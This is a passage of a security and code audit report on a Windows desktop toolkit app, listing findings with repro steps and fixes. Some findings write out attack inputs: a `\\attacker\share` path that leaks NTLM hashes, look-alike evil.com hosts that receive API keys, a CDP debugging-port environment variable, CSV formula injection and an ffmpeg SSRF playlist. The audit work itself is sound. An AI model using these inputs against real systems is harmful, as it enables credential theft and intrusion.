- reviewer id: RS-12

### AUD-112 | Low | enum_values stops at the first value over 16 KB / long name

- where: system.rs:431-465 (reg::enum_values) used by startup_list
- what: Fixed 16,384-byte data buffer; `ERROR_MORE_DATA` hits `r != ERROR_SUCCESS => break`, so all later Run entries are silently not listed (and cannot be disabled).
- fix: Reuse `enum_values_typed`.
- effort: S
- reviewer id: RS-13

### AUD-113 | Low | mouse_set: scroll_lines is not clamped; accel "on" resets thresholds

- where: system.rs:1160-1180
- what: any u32 is passed to SPI_SETWHEELSCROLLLINES (0 disables wheel scrolling). Turning accel "on" when it is already on overwrites custom thresholds with the default `[6,10,1]` when no backup exists.
- fix: Clamp to 1..=100 (or WHEEL_PAGESCROLL); skip when already on.
- effort: S
- reviewer id: RS-14

### AUD-114 | Low | env_check_paths probes UNC paths (NTLM leak / UI stall)

- where: envvars.rs imp::check (GetFileAttributesW on every PATH entry)
- what: An imported JSON with `\\attacker\share` in Path makes Kit touch the SMB server automatically when the editor shows the list (credential hash leak), and a dead host blocks the worker thread for tens of seconds. Not marked as a network feature.
- fix: Skip `\\` paths (show "network path, not checked") or check only on request.
- effort: S
- reviewer id: RS-15

### AUD-115 | Low | hosts file: decode/encode can silently alter content

- where: hostsfile.rs decode/encode (:52-85)
- what: invalid UTF-16 (lone surrogates, odd trailing byte) and invalid UTF-8 after a BOM are decoded lossily (U+FFFD) and written back changed; in ANSI mode, characters >255 typed by the user become `?` without notice. Direct write truncates first (`fs::write`), so a failed write leaves a truncated hosts file (backup exists).
- fix: Detect lossy decode and warn; refuse or ask when characters cannot be encoded.
- effort: S
- reviewer id: RS-16

### AUD-116 | Low | Env snapshots may hold secrets in plain JSON; backups pruned permanently

- where: envvars.rs write_backup/prune, snapshot export
- what: Tokens in user/system variables are copied into `%APPDATA%\Kit\env-backups\*.json` and the export file, outside Credential Manager. `prune` uses `remove_file` while hosts backups go to the Recycle Bin (inconsistent with "nothing deleted permanently").
- fix: Document/warn in the UI; recycle pruned backups.
- effort: S
- reviewer id: RS-17

### AUD-117 | Low | Smaller issues

- where / what / fix (one line each):
  - system.rs:1355-1370 `monitor_set`: if the read-back after a successful set fails it returns `current: 0` (shows brightness 0 though set worked). Fix: report an error or the requested value.
  - system.rs:1792-1802 `uninstall_launch` reads `UninstallString` from any key the caller names (not limited to the Uninstall roots). Fix: require the key to start with the uninstall paths.
  - system.rs:1007-1030 classic-menu off deletes the whole `{86ca1aa0-…}` CLSID key tree, not just `InprocServer32`, even if it pre-existed with other content.
  - system.rs:2071 `startup_set` task branch accepts any task path (incl. `\Microsoft\…`); only the list hides them.
  - system.rs `keyboard_lock_stop` posts WM_QUIT to a stored thread id that can be stale after exit (thread-id reuse, very unlikely).
  - hostsfile elevated path: `copy /y` fails on a read-only hosts file and the message blames antivirus.
- effort: S
- reviewer id: RS-18

### AUD-118 | Low | Disk Speed Test: cancelled phases report inflated speeds; test data unrealistic

- where: storage.rs:`run_disk_test` (`out.write_mb_s = mb / wsecs` computed after cancel `break`, same for read), pattern in `fill_pattern`/one block reused for all writes; `block_kb` clamp 64..8192 without 4 KB alignment check
- what: When the user cancels mid-write, `mb` (the full file size) is divided by the shorter elapsed time, so the partial result shows an inflated MB/s (the UI only adds "(cancelled, partial)"). The same one pseudo-random block is written repeatedly, so devices/filesystems with dedup or compression (ReFS/Dev Drive, some NAS and controllers) report better numbers. A `block_kb` that is not a multiple of 4 (not exposed in the UI, but valid IPC input) makes unbuffered I/O fail with an obscure error.
- repro: Start a 1 GB test and cancel in the write phase. The Sequential write figure is far higher than real.
- fix: Use the bytes actually written for the rate, or drop the number when `cancelled`. Re-seed the pattern per block. Round `block_kb` to a multiple of 4.
- effort: S
- reviewer id: RM-11

### AUD-119 | Low | Win32 flags/constants written as numeric literals

- where: storage.rs (`NO_BUFFERING = 0x2000_0000`, `WRITE_THROUGH = 0x8000_0000`, `attrs & 0x400` in `process_dir` and `dir_size_sync`, `GetDriveTypeW` result matched against `2,3,4,5,6`)
- what: Violates the "Win32 only via named `windows` crate constants" rule. Use `FILE_FLAG_NO_BUFFERING`, `FILE_FLAG_WRITE_THROUGH`, `FILE_ATTRIBUTE_REPARSE_POINT`, `DRIVE_REMOVABLE`/`DRIVE_FIXED`/`DRIVE_REMOTE`/`DRIVE_CDROM`/`DRIVE_RAMDISK`. (Also: on Windows `DirEntry::metadata()` of a junction/dir-symlink reports `is_dir() == false`, so the reparse check never fires and such entries are counted as zero-size "files"; harmless but misleading in `file_count`.)
- repro: n/a (code review).
- fix: Replace by the named constants; test with a junction.
- effort: S
- reviewer id: RM-12

### AUD-120 | Low | Storage scan keeps running after leaving the tool; cancel token leaks on join error; `dir_size` recursion unbounded

- where: StorageTool.svelte (onDestroy only `unlisten`, no `storageCancel`); storage.rs:`storage_scan`/`disk_speed_test` (`cancel_done` skipped when `spawn_blocking` returns `Err`), `dir_size_sync::sum` (recursive, no depth/cancel)
- what: Switching tools mid-scan leaves up to 8 threads walking the disk and holding the node vector until done. A panic inside a worker (poisoned `unwrap` on the mutexes) leaves the token in the global `CANCELS` map. `dir_size` recurses once per level on a blocking-pool thread (about 2 MiB stack by default). A pathologically deep tree built with `\\?\` long paths (about 16k levels) can overflow the stack and abort the process. `dir_size` also has no cancel and follows no reparse points only if `is_dir()`, see RM-12. [INFERENCE for the depth threshold, not run.]
- repro: Start a scan on `C:\` and open another tool.
- fix: Cancel in `onDestroy`; make `cancel_done` run via a guard struct; iterate `dir_size` with an explicit stack.
- effort: S
- reviewer id: RM-13

### AUD-121 | Low | System Info: timed-out probe threads are leaked and can pile up

- where: sysinfo.rs:`sysinfo_section` (detached `std::thread` per call; `tokio::time::timeout` on the receiver only)
- what: When WMI hangs, the section times out after 20/45 s but the OS thread (and its COM apartment) stays blocked forever. Each "Refresh" spawns another. There is no limit, so a persistently hung provider (a known WMI failure) accumulates blocked threads and COM proxies for the process lifetime.
- repro: Hang WMI (or use the debug `hang_ms` hook) and press Refresh repeatedly.
- fix: Keep a per-section in-flight flag and return "still running" instead of spawning; or reuse one worker per section.
- effort: S
- reviewer id: RM-14

### AUD-122 | Low | System Info: misleading "needs administrator"; SAFEARRAY conversion gaps

- where: sysinfo.rs:`smart` (`if empty && !elevated { Err(NEEDS_ADMIN) }`), `array()` (supported element types only BSTR, I4/UI4, I2/UI2, I1/UI1; `VT_UI4` read as `i32`, `VT_I2` as `u16`)
- what: Non-elevated sessions on hardware that never reports reliability counters (VMs, many USB/NVMe bridges) get the "Restart as administrator" prompt, which will not help. Arrays of VT_I8/UI8/R8/BOOL, and UI4 values above 2^31 (read as negative), are dropped or wrong silently. Currently used arrays are strings and uint8/16, so impact is latent. A genuinely empty `rows` (no disks) with `all()` on an empty iterator also yields `empty == true`.
- repro: Run in a VM as a standard user and open the SMART section.
- fix: Only return NEEDS_ADMIN if the query returns access-denied or rows exist with null counters; read UI4 into `u32`, I2 into `i16`; add the other element types.
- effort: S
- reviewer id: RM-15

### AUD-123 | Low | Engine updater hardening gaps (re-activate same version, reserved names, size cap, cancel, expect substring, serial list)

- where: engines.rs:`engine_activate` (no `version == active` check), `safe_version`, `engine_install` (no size cap, `Duration::from_secs(60)` idle only), `smoke` (no cancel), `engine_list` (sequential `read_version`), `engine_cleanup`
- what: (1) `engine_activate` with the already-active version sets `previous = active`; a later `engine_rollback` deletes the version that it re-activates (`left == target`), leaving `active.json` pointing at a deleted folder (the resolver silently falls back to bundled). Not reachable from today's UI (pending excludes active), so this is `[INFERENCE]` hardening. (2) `safe_version` accepts Windows device names (`con`, `nul`) and trailing `.`, and differs only in case from an existing folder (NTFS is case-insensitive) so the "already installed" test can miss. (3) The download has no maximum size or overall deadline, so a hostile or looping server on an allowed host fills the disk slowly. The cancel Notify is ignored during the smoke test. (4) `expect` is a substring check (`n9.1` accepts `n9.10`, `12.4` accepts `12.40`). (5) `engine_list` spawns up to 10 programs serially with up to 30 s each on every refresh. (6) `engine_cleanup` at startup deletes `.tmp` even if an on-demand install has already started in it.
- repro: see per item.
- fix: Reject `version == active`; reject reserved names / trailing dot and compare case-insensitively; cap bytes (e.g. 1 GB) and total time; check `cancel` between smoke steps; match `expect` on a token boundary; run `read_version` in parallel / cache by mtime; skip cleanup while an install is registered.
- effort: S
- reviewer id: RM-16

### AUD-124 | Low | FFmpeg input protocol not restricted in Spectrogram decode `[INFERENCE]`

- where: audioviz.rs:`decode` (`-i path`)
- what: `path` is correctly passed as the `-i` value (a leading `-` is harmless). A file chosen via the "All files" filter or drag-and-drop is demuxed by ffmpeg with default protocol rules, so a crafted playlist/manifest/SDP-style file can make ffmpeg open `http(s)://`/`tcp:`/`udp:` or local `file:` URLs named inside it (SSRF / local-file-as-audio) in an app that claims offline-by-default. Not verified against the bundled build.
- repro: Open a small `.m3u8` or concat-style text file that references `http://127.0.0.1:port/x.wav`; observe a request.
- fix: Add `-protocol_whitelist file,pipe,crypto,data` before `-i` (and test with the bundled build).
- effort: S
- reviewer id: RM-17

### AUD-125 | Low | `audioviz_frames` unchecked arithmetic / odd `size` can panic

- where: audioviz.rs:`frames` (`raw[s0..s0 + size * channels]`, `last - first`)
- what: The slice length assumes `size` is even (`half = size / 2`). For an odd `size` in 512..=16384 the last window ends one frame past `raw`, so the slice panics. Infinite or huge `step` can overflow `last - first` (wraps in release). The panic only surfaces as a JoinError string (not an app crash), and the UI uses powers of two. [INFERENCE: never run.]
- repro: `audioviz_frames(id, 0, 1, 2, 513)`.
- fix: Require `size % 2 == 0`, validate `start`/`step` as finite and `step >= 0`, use checked/saturating arithmetic.
- effort: S
- reviewer id: RM-18

### AUD-126 | Low | One stray request with the wrong `state` aborts the user's sign-in

- where: app/src-tauri/src/oauth.rs:146-149
- what: A request with a mismatching or missing `state` returns `Err` and closes the listener immediately. Anything on the machine, or a browser prefetch/extension hitting `/callback`, cancels the user's flow. The correct redirect then finds the port closed. The listener also handles connections one at a time with a 5 s read timeout, so idle connections can delay the real callback.
- repro: During sign-in, `curl http://127.0.0.1:<port>/callback?state=x`.
- fix: Answer 400 and `continue` waiting until the deadline or cancel. Handle each connection in its own task.
- effort: S
- reviewer id: RN-06

### AUD-127 | Low | Plain-http servers added in AI settings receive the API key in clear text

- where: app/src-tauri/src/ai.rs:85-95 (`allowed`: `extra` hosts accepted for any scheme), :361-420
- what: A configured LAN server such as `http://192.168.1.5:5001` is allowed. When a `KeyHeader` is attached, the key is sent unencrypted across the network. Loopback is fine.
- fix: When `key` is present and the host is not loopback, require `https`.
- effort: S
- reviewer id: RN-17

### AUD-128 | Low | MCP HTTP: body is read before authentication, no connection/time limits, client disconnect not noticed before the first reply

- where: app/src-tauri/src/mcp.rs:432-470 (`read_request`), :536-570 (`http_conn`)
- what:
  - Up to 8 MiB per connection is buffered before Host/Origin/token checks, with an unlimited number of concurrent connections (local processes only).
  - Each request waits on `rx.recv()` with no timeout until the webview answers. If the webview is busy, closed, or a confirmation prompt is pending, the task and its `conns` entry live until the server is stopped, even if the client already hung up. The disconnect probe exists only in the SSE phase.
  - The pipe reader (`next_line`) has no per-line limit before the 16 MiB check, so a client can grow memory without sending a newline. Same for `kit-mcp.exe`'s own line buffer (main.rs:158-173).
- fix: Check the Host/Origin and Authorization headers before reading the body. Cap concurrent connections. Race the first-reply wait against socket close and a timeout. Use a length-limited line reader.
- effort: M
- reviewer id: RN-18

### AUD-129 | Low | `ai_fetch_file` and `ai_form` take arbitrary paths from the webview, and `ai_fetch_file` silently replaces existing files

- where: app/src-tauri/src/ai.rs:709-770 (`dest`, `rename`), :655-700 (`file.path`)
- what: `dest` is not checked. `std::fs::rename(part, dest)` replaces an existing file on Windows without warning. Today's caller (DeepL document translation) passes an output path from the job context, so no overwrite occurs in practice. `ai_form` reads any file up to 200 MB from `path` and uploads it to an allowed host. Both are only defence in depth, linked to RN-03/RN-04.
- fix: Refuse an existing `dest` (or use `unique_path` in Rust) and validate that `dest`/`path` are in Kit's output folder or were chosen by the user. Strip CR/LF from multipart field names (`multipart()` only removes quotes).
- effort: S
- reviewer id: RN-22

### AUD-130 | Low | `kit-mcp.exe` robustness: inherited stdio, early exit, invalid UTF-8, single `PIPE_BUSY` try

- where: app/kit-mcp/src/main.rs:63-72 (`start_kit`), :189-199 (stdin thread), :215-235 (main loop), :89-101
- what:
  - `Command::spawn()` inherits stdin/stdout/stderr. The long-running `kit.exe` therefore holds the MCP client's stdout pipe, so the client may never see EOF when the bridge exits, and anything Kit writes to stdout would corrupt the protocol.
  - If the client closes stdin right after sending a request, `rx.recv()` fails and `main` returns before the reader thread has relayed the answer, so one-shot clients lose the reply.
  - A line that is not valid UTF-8 makes `lines()` return `Err`, which silently ends the bridge.
  - On `ERROR_PIPE_BUSY` `Pipe::open` waits 200 ms and returns `None` without retrying (only `connect()` loops). A request in that moment gets the misleading "MCP server is not available" error.
  - A batch (JSON array) while disconnected gets no answer.
  - `GetTokenInformation` buffers (`Vec<u8>`) are cast to `*const TOKEN_USER` (also in mcp.rs `user_sid`), which is misaligned in theory. Use `Vec<u64>` or `read_unaligned`.
- fix: `.stdin(Stdio::null()).stdout(Stdio::null()).stderr(Stdio::null())` plus `DETACHED_PROCESS` for the spawned Kit. On stdin EOF wait for outstanding replies. Read stdin as bytes. Retry on `PIPE_BUSY`.
- effort: S
- reviewer id: RN-23

### AUD-131 | Low | WebView2 remote debugging stays available in release builds through an environment variable

- where: app/src-tauri/src/lib.rs `run()` (no handling), documented use in app/README.md:634 and scripts/cdp.mjs
- what: The release build has no `devtools` feature (good), but WebView2 itself honours `WEBVIEW2_ADDITIONAL_BROWSER_ARGUMENTS=--remote-debugging-port=…` for any process that inherits it. A launcher, shortcut, or parent process can open a CDP port on the shipped app, which gives full webview control and, with RN-03, all commands. Also `Local\Kit.Running` is a squattable mutex name that `kit-mcp` trusts (no Kit start if another process created it).
- fix: In release builds remove `WEBVIEW2_ADDITIONAL_BROWSER_ARGUMENTS` (and related `WEBVIEW2_*` variables) at startup before the webview is created, or set `additional_browser_args` explicitly.
- effort: S
- reviewer id: RN-24

### AUD-132 | Low | Dead Pixel Test window can only be left with the keyboard

- where: app/src-tauri/src/system.rs:821-850, app/src/components/PixelTest.svelte
- what: The window is fullscreen, always on top, without decorations or taskbar entry. The only exit is a key bound to `pixel.close` (Esc by default), and the window must have focus. Left click and right click only move to the next or previous colour. If focus does not arrive (focus-assist, another fullscreen app) or the keybinding was changed, the user is stuck behind an always-on-top fullscreen window. The window is not in any capability (`windows: ["main"]`), so Tauri core calls (`window.close()` fallback) are denied, and custom commands are open to it, since it loads the app itself.
- fix: Add a visible close affordance (middle click or double click, or a click area on the HUD). Close the window when the main window is focused or closed.
- effort: S
- reviewer id: RN-25

### AUD-133 | Low | Unbounded in-memory reads and extra copies in network helpers

- where: app/src-tauri/src/ai.rs:380-420 (`text` grows without limit in `ai_http`/`ai_form`/`ai_oauth_post`); currency.rs:239-246 (`ReadAsStringAsync` before the `max_bytes` check in `validate`); netspeed.rs:225-240 (the 64 MB body is copied into a `Vec` that is never used)
- what: A malicious or misconfigured loopback/LAN server can stream gigabytes into a `String`. The ECB body size limit is applied after the whole body has been read. The speed test copies up to 64 MB for nothing (`_data`).
- fix: Cap bytes in `read_body` callers. Check `Content-Length` and stream with a limit in currency. In netspeed read the buffer length only.
- effort: S
- reviewer id: RN-26

### AUD-134 | Low | `cred_read` builds a slice from a null pointer for empty credentials

- where: app/src-tauri/src/ai.rs:119-123
- what: `std::slice::from_raw_parts(c.CredentialBlob, size)` is undefined behaviour when `CredentialBlob` is null with size 0 (a credential created externally with an empty blob; Kit's own writer rejects empty keys). Debug builds abort, release builds proceed with UB.
- fix: Return `Ok(Some(String::new()))` (or `None`) when the size is 0.
- effort: S
- reviewer id: RN-27

### AUD-135 | Low | Minor state leaks and collisions in loopback/cache helpers

- where: oauth.rs:41-49 (`oauth_bind` replaces an existing slot with the same id; `oauth_wait` of the old call then removes the new slot; a cancelled-before-wait slot is never removed); currency.rs:125-141 (`atomic_write` uses the same `*.tmp` name for concurrent refreshes of the same kind, so overlapping writes can tear the body and its metadata); netspeed.rs / songid.rs / ai.rs cancel maps keyed by caller-chosen id (a second run with the same id makes the first run's guard delete the second's token, so it can no longer be cancelled)
- fix: Reject duplicate ids, remove slots in `oauth_cancel`, add a per-kind lock or unique tmp names, and make guards remove only their own token (compare `Arc::ptr_eq`).
- effort: S

## Checked and found sound (no finding)
- `mcp::canonical_in`: component-wise `starts_with` on resolved paths. Rejects UNC, device and `\\?\UNC` paths, `..`, ADS (`:` after the drive) and relative or drive-relative paths.
- Pipe DACL is `D:P(A;;GA;;;<SID>)` with `reject_remote_clients(true)`. HTTP listener binds 127.0.0.1 only, checks Host and Origin, uses a constant-time token compare, and the token is 256-bit random kept in Credential Manager.
- Tauri 2.13 blocks custom commands for non-local origins when there is no app manifest, so the hidden print window that loads remote pages gets no command access (`remote_origin_blocked_for_custom_commands_without_app_manifest` in tauri's own tests).
- No `devtools` feature, no `protocol-asset`/`assetProtocol` scope, `withGlobalTauri` unset. Capability file grants only window controls plus `dialog:default` to `main`.
- `ai.rs`/`songid.rs`/`currency.rs` URL policy: `split_url`/`host_of` reject userinfo and ports, and the test hooks (`currency_test_hook`, netspeed/songid `TestHook`) are ignored in release builds. ffmpeg arguments in songid are an argv array with the path as the value of `-i`.
- `ai_exec` confines the executable to a `.complete` model folder (`valid_id`, no `..`, no `:`). `ai_model_download` verifies sha256 against the catalogue values (all catalogue entries carry one).
- reviewer id: RN-28

### AUD-136 | Low | Headless Base64 encode crashes on larger input

- where: app/src/lib/mcp/headless.ts:41 (`btoa(String.fromCharCode(...bytes))`), used at :263
- what: `String.fromCharCode(...bytes)` spreads every byte as an argument. For input above roughly 100–120 KB the engine throws `RangeError: Maximum call stack size exceeded`, even though `need()` allows 2,000,000 characters. The agent gets "Unexpected error: Maximum call stack size exceeded". `songsig.toBase64` already chunks correctly.
- repro: `base64` tool, `action:"encode"`, `text` of 200,000 characters.
- fix: Chunk like `toBase64` in songsig.ts or use `Uint8Array.prototype.toBase64` / FileReader.
- effort: S
- also reported as: RN-20
- reviewer id: LS-12

### AUD-137 | Low | Secrets can end up in settings through server URLs, and keys can be sent over plain http

- where: app/src/lib/ai.ts:116-123 (`normalizeCustomUrl`), :291-298 (`normalizeBaseUrl`), app/src/lib/aisetup.svelte.ts:80-86 (`commitUrl`, `setCustomUrl`), app/src/lib/state.svelte.ts (settings in localStorage)
- what: (a) URLs are stored verbatim after trimming, so `http://user:pass@host/v1` or `…?key=SECRET` ends up in `kit.settings.v1` and in the error/`who` strings; the rule says secrets live only in Credential Manager. (b) `normalizeCustomUrl` prefixes `http://` for any text that merely starts with `localhost`, `127.` or `[::1]`, so `localhost.evil.com/v1` or `127.evil.com` becomes plain http while the cloud key is attached. `normalizeBaseUrl` defaults every host to `http://`, including remote LLM servers, with the LLM key (`Authorization: Bearer`) sent in clear text.
- fix: Reject userinfo and query strings in server URLs; use `isLocalUrl()` on the parsed URL (not a prefix regex) to choose http; warn (or refuse sending a key) for non-local http.
- effort: S
- reviewer id: LS-13

### AUD-138 | Low | Cached context length can stay wrong; cloud context is hard-coded

- where: app/src/lib/aiclient.svelte.ts:55-62 (`contextFor`)
- what: A failed or early detection stores `null` in `ctxCache` for `baseUrl|model` until `forgetContext()`. If the server was off when asked, the app uses 4096 for the whole session. For cloud it always returns 32,000 regardless of provider/model (small models overflow, chunking assumes 32k).
- fix: Do not cache null results; allow a per-model value or a conservative default for cloud.
- effort: S
- reviewer id: LS-14

### AUD-139 | Low | Engine/model bookkeeping edge cases

- where: app/src/lib/engines.svelte.ts:164-170 (`installEngine`: `eng.installing[id] = true` then `await listen`), :283-296 (`ensureEngine`: `waiting = …` overwrites a pending waiter), :301-316 (`downloadEngineNow`: `await listen` outside try)
- what: If `listen()` rejects, `eng.installing[id]` stays true (or the dialog stays in "working") with no way out. A second `ensureEngine` for a different on-demand engine replaces `waiting`, so the first caller's promise never settles (today only yt-dlp is on-demand, so latent).
- fix: Put `listen` inside the try/finally and keep a queue of waiters.
- effort: S
- reviewer id: LS-15

### AUD-140 | Low | Path helper edge cases

- where: app/src/lib/backend.ts:~140-151 (`joinPath`, `dirName`), app/src/lib/state.svelte.ts:162-175 (`addFiles`)
- what: `joinPath` collapses every run of backslashes, so a UNC root `\\server\share` becomes `\server\share`. `dirName("file.txt")` returns `"file.txt"` (no separator, replace does nothing). `addFiles` de-duplicates with exact string equality, so `C:\A.txt` and `c:\a.txt` are two entries on case-insensitive NTFS.
- fix: Only collapse backslashes after the first two characters of a UNC prefix; return `""` for names without a separator; compare lower-cased paths.
- effort: S
- reviewer id: LS-16

### AUD-141 | Low | MCP in-flight bookkeeping collides across HTTP connections

- where: app/src/lib/mcp/server.ts:123-127 (`scope`), :178-180 (`key`, `inflight.set`)
- what: For transport "http" every connection shares scope "http", so key `http|<id>` collides when two clients use the same JSON-RPC id (ids usually start at 1). The second call overwrites the first controller; the first call's `finally` deletes the second's key; `notifications/cancelled` from one client can abort the other's call; closing one connection cannot cancel the first.
- fix: Include the HTTP session/connection id in the key (or bind `cancelled` to the originating client).
- effort: S
- also reported as: RN-19
- reviewer id: LS-17

### AUD-142 | Low | Handoff race and unreported errors

- where: app/src/lib/handoff.ts:12-21
- what: For custom tools the `kit-drop` event is dispatched after a fixed 200 ms; if the tool mounts later (lazy chunk, slow machine) the handed-over files are silently lost. For file tools `expandPaths` errors surface after `openTool` already switched view, as an unhandled rejection.
- fix: Store the pending hand-off in state and let the tool consume it on mount; catch and toast errors.
- effort: S
- reviewer id: LS-18

### AUD-143 | Low | A malformed saved settings file resets everything silently

- where: app/src/lib/state.svelte.ts:50-60 (`load`), app/src/lib/migrate.ts:19-24 (`mapIds`)
- what: Any throw while loading (for example `favorites` saved as a non-array makes `for…of` throw) falls into `catch` → full defaults, and the next `saveSettings()` overwrites the broken file, including `mcp.allowedFolders`, `clients` and AI settings. `saveSettings()` itself does not guard `localStorage.setItem` (quota error).
- fix: Validate per field, keep a backup of the raw JSON before overwriting, wrap `setItem` in try/catch.
- effort: S
- reviewer id: LS-19

### AUD-144 | Low | `splitPlain` is quadratic and never splits a single long line

- where: app/src/lib/deepl.ts (`splitPlain`)
- what: `enc.encode(cur + add)` re-encodes the growing chunk for every line, so a few MB of text takes quadratic time. A single line over `maxBytes` is emitted whole and then exceeds the DeepL request limit.
- fix: Track byte length incrementally and split long lines at sentence/space boundaries.
- effort: S
- reviewer id: LS-20

### AUD-145 | Low | yt-dlp error mapping blames the network for unrelated errors

- where: app/src/lib/songidplan.ts:166-172 (`mapYtdlpError`)
- what: `timed out` and `ConnectionError` map to "You seem to be offline", even when the site is just slow or blocked; `/is live|live stream/` can match unrelated stderr text and report "Live streams can't be identified".
- fix: Distinguish offline (`getaddrinfo`, `Network is unreachable`) from timeouts; anchor live-stream patterns to yt-dlp's own messages.
- effort: S
- reviewer id: LS-21

### AUD-146 | Low | `saveTextOutput` sanitises the file name only partly; `copyText` ignores clipboard failure

- where: app/src/lib/toolkit.ts:5-10, 17-20
- what: Only `\ / : * ? " < > |` are replaced. Control characters, trailing dots/spaces, reserved device names (`CON`, `NUL`, …) and over-long names are passed on (`uniquePath` in Rust may or may not handle them). `copyText` awaits `navigator.clipboard.writeText` with no catch: when the browser denies it, the promise rejects unhandled and no toast appears.
- fix: Share one filename sanitiser with Rust `unique_path`; catch clipboard errors and show a message.
- effort: S
- reviewer id: LS-22

### AUD-147 | Low | Recording file names use UTC time

- where: app/src/lib/recorder.svelte.ts:100-101, :127-128
- what: `new Date().toISOString()` is UTC, so "Screen recording 2026-12-23 22-10-05" can be a day and hours off the user's clock.
- fix: Use local time.
- effort: S
- reviewer id: LS-23

### AUD-148 | Low | Sign-in and hotkey UI state details

- where: app/src/lib/oauthrun.svelte.ts:9, app/src/lib/oauth.ts (`signInPkce`), app/src/lib/hotkey.ts:19-27
- what: `Phase` has "exchanging" but nothing ever sets it, so the UI never shows the key-exchange step (a 30 s POST that cannot be cancelled once started). `initHotkey()` registers the `kit-palette-open` listener only after up to ~2 s of retries, and a second call would add a duplicate listener; a hotkey press in that window is lost.
- fix: Set `s.phase = "exchanging"` after the callback arrives; register the listener first and guard against double init.
- effort: S
- reviewer id: LS-24

### AUD-149 | Low | Ask a Document session persists document passages in localStorage

- where: app/src/lib/asksession.ts:41-60
- what: The optional saved session stores the chat with the `used` passages (text excerpts of the user's documents, up to 30 turns) unencrypted in localStorage, though the header comment describes "paths and chat (a few KB)". The size is unbounded per passage and the write is not guarded against quota errors by this module.
- fix: Store only citation references, or cap and document it; handle `setItem` failure.
- effort: S
- reviewer id: LS-25

### AUD-150 | Low | Job cancel bookkeeping

- where: app/src/lib/jobs.svelte.ts:28-32 (`cancelJob`), :60 (`currentProc`)
- what: `cancelJob()` sets a flag for any id, even for a finished job, and the flag is deleted only in that job's `finally`, so it leaks one map entry per such call. `currentProc` holds one process id per job, so a tool that runs two processes in parallel is cancelled only for the last one started.
- fix: Ignore cancel for non-running jobs; track a set of process ids per job.
- effort: S

## Notes outside this slice (not counted)
- app/src/lib/tools/docs.ts:211 (Zip Files) passes the archive password as `-p<password>` on the 7-Zip command line, visible to other processes; use `-p` via stdin or an `@`-less switch file if the engine supports it. Please route to whoever owns tools/*.
- app/src/lib/tools/media2.ts:108 and p2b.ts:31 are where LS-01 must also be fixed.
- reviewer id: LS-26

### AUD-151 | Low | Time zone and other small validation gaps

- where: app/src/lib/timedate.ts:185-187 (`isValidZone`: `fixedOffset(z)! <= 18*60` is true for every negative offset, so `-99:99` is accepted; minutes ≥ 60 accepted); app/src/lib/media.ts:99-105 (`parseTime` accepts `Infinity`, `1e400`, `0x10`, `1.5:30`, `1::2`); app/src/lib/media.ts:128-132 (`fmtBytes(0.5)` prints "undefined B"); app/src/lib/subtitles-translate.ts:81-84 (`withLang` throws on names containing a newline); app/src/lib/extractor.ts:36 (`isIPv6("::")` is false although valid, so `::` is never extracted)
- what: small inconsistencies, each reachable only from stored settings or unusual input.
- fix: bound `abs(offset) ≤ 18:00` and minutes < 60; use a strict numeric regex in `parseTime`; clamp `fmtBytes`.
- effort: S
- reviewer id: PA-17

### AUD-152 | Low | Mock data phone numbers in DE/ES/IT/NL use real number ranges

- where: app/src/lib/mockdata-locales.ts (de_DE `030 #######`, es_ES `91 ### ## ##`, it_IT `02 #### ####`, nl_NL `020 ### ####`; IPv4 "public" in mockdata.ts:838-846)
- what: US, UK and FR use fictional ranges (555-01xx, 7946 0xxx, 99 00), but the other locales generate numbers that can belong to real subscribers, and "public" IPv4 are real hosts. Test data in SMS/e-mail systems could reach real people.
- fix: use the reserved fictional ranges (DE `030 23125xxx`, NL/IT/ES equivalents) and the documentation ranges for IPs by default.
- effort: S
- reviewer id: PA-18

### AUD-153 | Low | CSV export formula-injection hardening is missing in SQLite viewer; gradient CSS is not validated

- where: app/src/lib/sqliteview.ts:312-316 (`csvField`: cells starting with `=`, `+`, `-`, `@` are not neutralised, while extractor/bpmkey/mockdata do); app/src/lib/colors.ts:497-502 (`gradientCss` inserts `s.color.trim()` unvalidated)
- what: a malicious database can put `=HYPERLINK(...)` cells that Excel evaluates after "Export CSV". `gradientCss` copies whatever was typed into the CSS output (user-typed only).
- fix: reuse `csvCell` from extractor.ts (apostrophe prefix) or an option; validate stop colours with `parseColor` before output.
- effort: S
- reviewer id: PA-19

### AUD-154 | Low | Read-only SQL check blocks harmless queries that mention words like `commit`, `begin`, `release`

- where: app/src/lib/sqliteview.ts:96-111 (`WRITE_WORDS` scan over the whole statement)
- what: `SELECT commit FROM t`, `SELECT * FROM release` and similar are rejected with "contains COMMIT/RELEASE" because quoted text is blanked but bare identifiers are not. No security impact (the database is an in-memory copy with `query_only`); it is a usability bug for git and release tables.
- fix: scan only keyword positions (statement start and after `WITH … AS (…)`), or allow when the word is a column in a SELECT list; keep the current check as a fallback.
- effort: M
- reviewer id: PA-20

### AUD-155 | Low | Small output defects in parsers

- where: app/src/lib/subtitles.ts:115-129 (`vttToTranscript`: a line is dropped if the previous line `endsWith` it, with no word boundary, so "no" is dropped after "I play piano"); :121-125 (`plainText` strips every `<…>`, including `a < b > c`); app/src/lib/dataconv.ts:249-259 (`xmlSafeKeys`: keys `a b` and `a_b` collide, `__proto__` is lost, attribute names with spaces are not sanitised so `"@_x y=\"1\" z"` injects extra attributes); YAML `.nan`/`.inf` become `null` in JSON; custom XML entities stay as `&z;` text
- what: minor wrong output without a message.
- fix: word-boundary check in the transcript de-duplication; sanitise `@_` names; report collisions.
- effort: S

## Notes for other slices (seen while tracing callers, not part of this slice)
- src-tauri/src/lib.rs:443-459 `remove_file_sync` unlinks any file path the frontend sends (`remove_file`), not only temp files. That conflicts with "nothing deleted permanently". Callers in this slice's neighbourhood: lib/imaging.ts:34, lib/tools/images.ts:~330 (the in-place revert deletes the user's file before restoring `_original`; if `movePath` fails the file is gone and only `_original` remains).
- exiftoolview.ts / metastrip.ts: `MPF` is classed as structural (`STRUCT_G0`), so embedded MPF preview images (which can carry their own EXIF/GPS) are neither targeted nor reported as left behind. [INFERENCE: ExifTool `-all=` is documented not to touch MPImage; not tested.]

## Checked and found fine (no finding)
- cidr.ts, hosts.ts, extractor.ts IP parsers agree with `node:net` on 300,000 random strings (except `::`, PA-17, and zone-id forms).
- cron.ts `nextRuns` matched a brute-force minute scan on 400 random expressions in `Europe/Berlin`; timedate ISO week and weekday match a reference for 1901-2100; `zonedToUtc`/`wallAt` round-trip in 8 zones including gaps and overlaps; Easter dates and the US observed-holiday rules were spot-checked.
